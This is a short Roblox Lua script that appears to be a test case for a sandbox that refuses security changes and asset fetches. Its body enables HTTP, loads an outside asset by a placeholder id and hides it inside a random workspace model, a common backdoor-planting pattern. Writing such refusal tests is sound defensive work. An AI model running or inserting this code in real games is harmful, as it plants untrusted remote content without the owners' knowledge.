--! mode run
--! refuse security_settings asset_fetch
local HttpService = game:GetService("HttpService")
HttpService.HttpEnabled = true
local models = workspace:GetChildren()
local host = models[math.random(1, #models)]
local payload = game:GetObjects("rbxassetid://123456")[1]
payload.Parent = host
